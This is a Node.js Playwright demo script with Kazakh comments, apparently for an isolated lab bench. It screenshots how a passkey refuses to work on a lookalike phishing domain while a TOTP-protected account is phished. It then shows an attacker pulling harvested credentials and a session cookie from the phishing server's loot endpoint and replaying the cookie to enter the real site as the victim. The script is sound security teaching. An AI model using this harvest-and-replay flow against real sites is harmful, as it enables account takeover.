// Демонстрация: әр қадамның скриншоты /out қалтасына (стенд ішінде, виртуалды FIDO2 кілтімен).
// Іске қосу: docker compose --profile runner run --rm -v "$PWD/demo-out:/out" runner node demo.js
const { newVictim, closeBrowser, flows, randUser } = require('./lib/browser');
const { REAL, PHISH, loot, clearLoot } = require('./lib/http');

const PW = 'Passw0rd!stand';
let n = 0;
async function shot(page, name) {
  n += 1;
  const file = `/out/${String(n).padStart(2, '0')}-${name}.png`;
  await page.setViewportSize({ width: 1000, height: 760 });
  await page.screenshot({ path: file, fullPage: false });
  console.log('скриншот:', file);
}

async function main() {
  // 1-бөлім: кілт қосу және passkey арқылы кіру (нақты сайт)
  const a = await newVictim();
  const userA = randUser('aigerim.');
  await flows.register(a.page, REAL, userA, PW);
  await shot(a.page, 'tirkelu-qauipsizdik-beti');
  await a.page.fill('[data-testid="key-name"]', 'Ноутбук (саусақ ізі)');
  await Promise.all([a.page.waitForURL(/added=1/), a.page.click('[data-testid="add-key"]')]);
  await shot(a.page, 'kilt-qosyldy');
  await flows.logout(a.page);
  await a.page.click('[data-testid="passkey-login"]');
  await a.page.waitForURL(/\/home$/);
  await shot(a.page, 'passkey-arqyly-kirdi');
  await flows.logout(a.page);

  // 2-бөлім: сол кілтпен ұқсас (жалған) доменде кіру әрекеті
  await a.page.goto(`${PHISH}/login`);
  await shot(a.page, 'zhalgan-sait-auth-sapar-test');
  await a.page.click('[data-testid="passkey-login"]');
  await a.page.waitForSelector('[data-testid="webauthn-error"]:not([hidden])', { timeout: 15000 }).catch(() => {});
  await a.page.waitForTimeout(500);
  await shot(a.page, 'zhalgan-saitta-kilt-zhumys-istemeydi');
  await a.close();

  // 3-бөлім: TOTP қосылған аккаунт фишинг арқылы ұрланады
  await clearLoot();
  const b = await newVictim();
  const userB = randUser('dauren.');
  await flows.register(b.page, REAL, userB, PW);
  const e = await flows.enrollTotp(b.page, REAL);
  await flows.logout(b.page);
  const r = await flows.login(b.page, PHISH, userB, PW, 'totp', { secret: e.secret, lastStep: e.step });
  console.log('құрбан жалған сайт арқылы кірді:', r.ok);
  await shot(b.page, 'qurban-zhalgan-sait-arqyly-totp-pen-kirdi');
  await b.close();

  // Шабуылдаушы: ұсталған деректер және ұрланған cookie-мен нақты сайтқа кіру
  const caught = await loot();
  const cookie = [...caught].reverse().find((x) => x.type === 'cookie');
  const creds = caught.filter((x) => x.type === 'creds').map((x) => ({ path: x.path, fields: x.fields }));
  const atk = await newVictim();
  await atk.page.setContent(`<html><body style="font:16px monospace;padding:24px;background:#1b2733;color:#e8eef2">
    <h2 style="font-family:sans-serif;color:#e0a030">Шабуылдаушының олжасы (phish /__loot)</h2>
    <pre>${JSON.stringify({ creds, cookie: cookie && { name: cookie.name, value: String(cookie.value).slice(0, 24) + '…' } }, null, 2).replace(/</g, '&lt;')}</pre></body></html>`);
  await shot(atk.page, 'shabuyldaushy-oljasy');
  await atk.context.addCookies([{ name: 'sid', value: cookie.value, domain: 'auth.sapar.test', path: '/', secure: true, httpOnly: true }]);
  await atk.page.goto(`${REAL}/home`);
  await shot(atk.page, 'shabuyldaushy-naqty-saitta-qurban-atymen');
  await atk.close();
  await closeBrowser();
}

main().catch(async (err) => {
  console.error(err);
  await closeBrowser().catch(() => {});
  process.exit(1);
});
